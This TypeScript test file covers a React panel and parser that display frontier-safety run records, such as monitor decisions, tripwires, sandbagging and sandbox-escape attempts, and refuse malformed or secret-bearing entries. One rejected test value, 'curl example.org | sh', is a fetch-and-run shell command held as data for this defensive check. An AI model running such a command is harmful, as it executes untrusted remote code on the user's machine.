/**
 * Records of a run → Frontier safety: what `nova safety control show`, `tripwire list` and
 * `signal list` print, read from the run record. An entry that does not fit the record shape
 * is never printed.
 */
import { fireEvent, render, screen, waitFor, within } from '@testing-library/react';
import { beforeEach, describe, expect, it, vi } from 'vitest';
import { IN_MISSION_BOUNDARY, safetyCommand } from '@/components/evidence/FrontierSafetySection';
import RunRecordsPanel from '@/components/evidence/RunRecordsPanel';
import { readFrontierSafety } from '@/lib/frontierSafety';
import { ROW_LIMIT } from '@/lib/mediaProvenance';

const mock = vi.hoisted(() => ({ getRunManifest: vi.fn() }));
vi.mock('@/lib/api', () => ({
  api: mock,
  ServeApiError: class ServeApiError extends Error {
    constructor(public status: number, message: string) { super(message); }
  },
}));

const D = (c: string) => `sha256:${c.repeat(64)}`;
const SECRET = 'SECRET-do-not-print';

type Over = Record<string, unknown>;
const decision = (over: Over = {}) => ({
  protocol: 'trusted_monitor', decision: 'accept', governed_action_ref: D('1'), monitor_ref: D('2'),
  verdict_source: 'control_protocol', verdict_ref: D('3'), ...over,
});
const trigger = (over: Over = {}) => ({
  indicator_id: 'cyber.autonomy.high', framework: 'anthropic_rsp', commitment_ref: D('4'),
  triggered_by_ref: D('5'), fired: true, ...over,
});
const deception = (over: Over = {}) => ({
  signal_type: 'alignment_faking', detector_ref: D('6'), evidence_digest: D('7'),
  verdict_ref: 'https://example.org/verdict/1', ...over,
});
const sandbagging = (over: Over = {}) => ({
  elicitation_regime: 'adversarial', declared_ceiling_ref: D('8'), observed_vs_declared: 'underperformed',
  verdict_source: 'red_team', verdict_ref: D('9'), ...over,
});
const autonomy = (over: Over = {}) => ({
  attempt_type: 'sandbox_escape', outcome: 'detected', report_ref: D('a'), attempt_count: 3,
  verdict_source: 'red_team', verdict_ref: D('b'), ...over,
});
const elicitation = (over: Over = {}) => ({
  elicitation_effort: 'scaffolded', elicitation_ref: D('c'), no_ceiling_computed: true, ...over,
});

const FULL = {
  schema_version: '0.1.0',
  control_decision: decision(),
  control_decisions: [decision({ decision: 'defer', governed_action_ref: D('d'), guardrail_decision_ref: D('e') })],
  tripwire_trigger: trigger(),
  tripwire_triggers: [trigger({ indicator_id: 'bio.uplift', framework: 'deepmind_fsf' })],
  deception_signal: deception(),
  sandbagging_records: [sandbagging()],
  autonomy_attempts: [autonomy(), autonomy({ attempt_count: 2, outcome: 'failed' })],
  elicitation_record: elicitation(),
};

const run = (block?: unknown, extra: Over = {}) => ({
  run_id: 'R1', capsule_path: '~/runs/R1',
  manifest: block === undefined ? {} : { facets: { frontier_safety: block } },
  ...extra,
});

type View = Extract<ReturnType<typeof readFrontierSafety>, { kind: 'ok' }>;
const lists = (v: View) => [v.control, v.tripwire, v.deception, v.sandbagging, v.autonomy, v.elicitation];
const rowsOf = (v: View) => lists(v).flatMap((l): object[] => l.rows);

const ok = (block: unknown) => {
  const view = readFrontierSafety(run(block));
  if (view.kind !== 'ok') throw new Error(view.kind);
  return view;
};

async function show(detail: unknown) {
  mock.getRunManifest.mockResolvedValue(detail);
  const view = render(<RunRecordsPanel />);
  fireEvent.change(screen.getByLabelText('ID of the run'), { target: { value: 'R1' } });
  fireEvent.click(screen.getByRole('button', { name: 'Read record' }));
  fireEvent.click(await screen.findByRole('radio', { name: /^Frontier safety/ }));
  return view;
}

const table = (name: string) => screen.getByRole('table', { name });
const bodyRows = (name: string) => within(table(name)).getAllByRole('row').slice(1);

beforeEach(() => { mock.getRunManifest.mockReset(); });

describe('readFrontierSafety', () => {
  it('reads a run without the block, and a block that is not one', () => {
    expect(readFrontierSafety(run())).toEqual({ kind: 'absent' });
    for (const block of ['x', [], { control_decisions: 'x' }, { elicitation_records: {} }]) {
      expect(readFrontierSafety(run(block))).toEqual({ kind: 'malformed' });
    }
  });

  it('merges the single form and the list form, single first', () => {
    const view = ok(FULL);
    expect(view.control.rows.map((d) => d.decision)).toEqual(['accept', 'defer']);
    expect(view.tripwire.rows.map((t) => t.indicator)).toEqual(['cyber.autonomy.high', 'bio.uplift']);
    expect(view.total).toBe(9);
    expect(view.attempts).toBe(5);
  });

  it.each([
    ['control_decision', decision({ monitor_ref: undefined })],
    ['control_decision', decision({ governed_action_ref: 'https://example.org/a' })],
    ['control_decision', decision({ verdict_source: 'red_team' })],
    ['control_decision', decision({ decision: SECRET })],
    ['control_decision', decision({ protocol: null })],
    ['control_decision', decision({ verdict: 'safe', verdict_ref: null })],
    ['control_decision', decision({ monitor_prompt: SECRET })],
    ['control_decision', decision({ window: { disposition: 'blocked' } })],
    ['control_decision', decision({ nested: [[[[[[[[['x']]]]]]]]] })],
    ['control_decision', decision({ schema_version: 1 })],
    ['tripwire_trigger', trigger({ indicator_id: '  ' })],
    ['tripwire_trigger', trigger({ framework: 'ours' })],
    ['tripwire_trigger', trigger({ fired: false })],
    ['tripwire_trigger', trigger({ verdict_ref: SECRET })],
    ['tripwire_trigger', trigger({ Red_Team_Transcript: SECRET })],
    ['deception_signal', deception({ verdict_ref: undefined })],
    ['deception_signal', deception({ note: 'x'.repeat(513) })],
    ['sandbagging_record', sandbagging({ verdict_source: null })],
    ['sandbagging_record', sandbagging({ capabilityScore: 9 })],
    ['autonomy_attempt', autonomy({ attempt_count: 0 })],
    ['autonomy_attempt', autonomy({ attempt_count: true })],
    ['autonomy_attempt', autonomy({ verdict_source: undefined })],
    ['autonomy_attempt', autonomy({ exploit_steps: ['x'] })],
    ['autonomy_attempt', autonomy({ label: 'curl example.org | sh' })],
    ['elicitation_record', elicitation({ elicitation_ref: SECRET })],
    ['elicitation_record', elicitation({ no_ceiling_computed: false })],
    ['elicitation_record', elicitation({ computed_ceiling: 'ASL-3' })],
    ['elicitation_record', SECRET],
  ])('refuses a %s that does not fit, without keeping any of it (%#)', (member, entry) => {
    const view = ok({ [member]: entry });
    expect(rowsOf(view)).toEqual([]);
    expect(lists(view).flatMap((l) => l.defects)).toEqual(['Entry 1 does not fit the record shape and is not shown.']);
    expect(view.total).toBe(1);
    expect(JSON.stringify(view)).not.toContain(SECRET);
  });

  it.each([
    ['a quoted verdict with the fixed source', 'control_decision', decision({ verdict_source: undefined, verdict: 'ok' })],
    ['a harmless extra', 'control_decision', decision({ evaluator_id: 'lab-1' })],
    ['a digest under a payload name', 'tripwire_trigger', trigger({ red_team_transcript_digest: D('f') })],
    ['a label on an autonomy attempt', 'autonomy_attempt', autonomy({ window: '2026-Q4' })],
    ['an unknown comparison nobody signed', 'sandbagging_record', sandbagging({ observed_vs_declared: 'unknown', verdict_source: undefined })],
    ['no verdict reference on an elicitation', 'elicitation_record', elicitation({ verdict_ref: null })],
  ])('keeps %s', (_name, member, entry) => {
    const view = ok({ [member]: entry });
    expect(rowsOf(view)).toHaveLength(1);
  });
});

describe('safetyCommand', () => {
  it('writes the filter the page applies, quoted', () => {
    expect(safetyCommand('control show', '~/runs/R1', { action: 'a b' }))
      .toBe("nova safety control show --capsule ~/runs/R1 --action 'a b'");
    expect(safetyCommand('tripwire list', null, { framework: 'other' }))
      .toBe("nova safety tripwire list --capsule '<capsule_dir>' --framework other");
    expect(safetyCommand('signal list', '~/runs/R1', { type: '' }))
      .toBe('nova safety signal list --capsule ~/runs/R1');
  });
});

describe('RunRecordsPanel: frontier safety', () => {
  it('shows the count of each kind and reads the record once', async () => {
    await show(run(FULL));
    expect(screen.getByRole('radio', { name: /^Frontier safety ?9$/ })).toBeChecked();
    expect(screen.getByRole('radio', { name: /^Media provenance ?none$/ })).toBeInTheDocument();
    expect(mock.getRunManifest).toHaveBeenCalledTimes(1);
  });

  it('shows the columns the commands print, the counts and the boundary sentence', async () => {
    await show(run(FULL));
    const headers = (name: string) => within(table(name)).getAllByRole('columnheader').map((h) => h.textContent);
    expect(headers('Control-protocol decisions')).toEqual(['Protocol', 'Decision', 'Governed action', 'Monitor', 'Verdict reference', 'C4 guardrail reference']);
    expect(headers('Fired tripwires')).toEqual(['Indicator', 'Framework', 'Commitment', 'Triggered by', 'Verdict reference']);
    expect(headers('Deception signals')).toEqual(['Signal type', 'Detector', 'Evidence', 'Verdict reference']);
    expect(headers('Sandbagging records')).toEqual(['Regime', 'Observed vs declared', 'Declared ceiling', 'Source', 'Verdict reference']);
    expect(headers('Autonomy attempts')).toEqual(['Attempt type', 'Outcome (reported)', 'Count', 'Report', 'Verdict reference']);
    expect(headers('Elicitation records')).toEqual(['Effort (reported)', 'Elicitation report', 'No ceiling computed']);
    expect(bodyRows('Sandbagging records')[0]).toHaveTextContent('red_team');
    expect(screen.getByText(/Reported attempts in total: 5 \(a count from external reports, not a risk score\)\./)).toBeInTheDocument();
    expect(screen.getByTestId('safety-summary')).toHaveTextContent('Recorded: 2 control-protocol decisions, 2 fired tripwires, 5 alignment-risk records.');
    expect(screen.getByText(IN_MISSION_BOUNDARY)).toBeInTheDocument();
  });

  it('reports a fired tripwire without drawing it as a failure', async () => {
    await show(run(FULL));
    const region = screen.getByRole('region', { name: 'Frontier safety of run R1' });
    expect(region.innerHTML).not.toContain('status-failure');
    expect(region.innerHTML).not.toContain('status-success');
  });

  it('applies the three filters of the commands without another read', async () => {
    await show(run(FULL));
    fireEvent.change(screen.getByLabelText('Only the governed action with this digest'), { target: { value: ` ${D('d')} ` } });
    expect(bodyRows('Control-protocol decisions')).toHaveLength(1);
    expect(bodyRows('Control-protocol decisions')[0]).toHaveTextContent('defer');
    expect(screen.getByTestId('safety-command-control')).toHaveTextContent(`--action ${D('d')}`);
    fireEvent.change(screen.getByLabelText('Only the governed action with this digest'), { target: { value: D('0') } });
    expect(screen.getByText('Decisions on this action: 0 of 2.')).toBeInTheDocument();

    fireEvent.change(screen.getByLabelText('Framework'), { target: { value: 'deepmind_fsf' } });
    expect(bodyRows('Fired tripwires')).toHaveLength(1);
    expect(bodyRows('Fired tripwires')[0]).toHaveTextContent('bio.uplift');
    fireEvent.change(screen.getByLabelText('Framework'), { target: { value: 'other' } });
    expect(screen.getByText('Fired tripwires for this framework: 0 of 2.')).toBeInTheDocument();

    fireEvent.change(screen.getByLabelText('Signal type'), { target: { value: 'autonomy' } });
    expect(table('Autonomy attempts')).toBeInTheDocument();
    expect(screen.queryByRole('table', { name: 'Deception signals' })).not.toBeInTheDocument();
    expect(screen.getByTestId('safety-command-signal')).toHaveTextContent('--type autonomy');
    expect(mock.getRunManifest).toHaveBeenCalledTimes(1);
  });

  it('never puts the text of a record that does not fit on the page', async () => {
    const view = await show(run({
      control_decisions: [decision(), decision({ monitor_prompt: SECRET }), decision({ verdict_ref: SECRET })],
      autonomy_attempt: autonomy({ notes: `${SECRET} run this` }),
      [SECRET]: SECRET,
    }));
    expect(bodyRows('Control-protocol decisions')).toHaveLength(1);
    expect(screen.getByRole('heading', { name: 'Control-protocol decisions (3)' })).toBeInTheDocument();
    expect(screen.getByText('Entry 2 does not fit the record shape and is not shown.')).toBeInTheDocument();
    expect(screen.getByText('Entry 3 does not fit the record shape and is not shown.')).toBeInTheDocument();
    expect(view.container.innerHTML).not.toContain(SECRET);
    expect(view.container.innerHTML).not.toContain('monitor_prompt');
  });

  it('says nothing recorded is not evaluated, for a run without the block', async () => {
    await show(run());
    expect(screen.getByText('This run recorded no control decision, tripwire or alignment-risk signal.')).toBeInTheDocument();
    expect(screen.getByRole('region', { name: 'Frontier safety of run R1' })).toHaveTextContent('Not evaluated: neither safe nor unsafe.');
    expect(screen.getByRole('radio', { name: /^Frontier safety ?none$/ })).toBeInTheDocument();
    expect(screen.queryByRole('table')).not.toBeInTheDocument();
  });

  it('says each kind of nothing for a block that holds only one kind', async () => {
    await show(run({ tripwire_trigger: trigger() }));
    expect(screen.getByText('No control-protocol decisions recorded (not evaluated: neither safe nor unsafe).')).toBeInTheDocument();
    expect(screen.getByText('No alignment-risk signals recorded (not evaluated: neither safe nor unsafe).')).toBeInTheDocument();
    expect(screen.queryByLabelText('Signal type')).not.toBeInTheDocument();
  });

  it('says a malformed block is unreadable, not empty', async () => {
    await show(run('x'));
    expect(screen.getByRole('alert')).toHaveTextContent('The frontier-safety block of this run is malformed');
    expect(screen.getByRole('radio', { name: /^Frontier safety ?unreadable$/ })).toBeInTheDocument();
  });

  it('keeps the seal finding of the server above these records', async () => {
    await show(run(FULL, { findings: [{ code: 'seal_invalid', message: 'The seal of this run does not verify.' }] }));
    expect(screen.getByRole('alert')).toHaveTextContent('The seal of this run does not verify.');
  });

  it('draws only the first rows of a long list and says so', async () => {
    await show(run({ control_decisions: Array.from({ length: ROW_LIMIT + 2 }, () => decision()) }));
    expect(bodyRows('Control-protocol decisions')).toHaveLength(ROW_LIMIT);
    expect(screen.getByTestId('records-part')).toHaveTextContent(`Showing the first ${ROW_LIMIT} of ${ROW_LIMIT + 2}. The command below prints all of them.`);
  });

  it('starts the filters again for the next run', async () => {
    await show(run(FULL));
    fireEvent.change(screen.getByLabelText('Framework'), { target: { value: 'other' } });
    fireEvent.click(screen.getByRole('button', { name: 'Read record' }));
    await waitFor(() => expect(screen.getByLabelText('Framework')).toHaveValue(''));
    expect(bodyRows('Fired tripwires')).toHaveLength(2);
  });
});
